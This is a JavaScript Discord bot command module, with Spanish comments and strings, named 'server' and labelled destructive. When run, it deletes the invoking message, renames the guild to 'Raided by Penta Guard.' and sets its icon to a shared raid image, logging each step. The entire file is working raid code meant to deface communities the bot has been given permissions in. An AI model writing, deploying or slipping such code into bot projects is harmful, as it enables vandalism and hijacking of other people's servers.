const { RAID_IMAGE } = require("../slash_bad/_shared");
const { safeRun } = require("../../src/utils/apiSafe");

module.exports = {
  name: "server",
  description: "Cambia nombre e icono del servidor (destructivo).",
  guildOnly: true,
  async execute(ctx) {
    await ctx.safeDelete();
    ctx.logger.warn("bad:server ejecutado", { guild: ctx.guild.id, by: ctx.user.id });

    await safeRun(() => ctx.guild.setName("Raided by Penta Guard."), {
      logger: ctx.logger,
      label: "server:name",
    });
    await safeRun(() => ctx.guild.setIcon(RAID_IMAGE), {
      logger: ctx.logger,
      label: "server:icon",
    });

    ctx.logger.info("server completado");
    return null;
  },
};
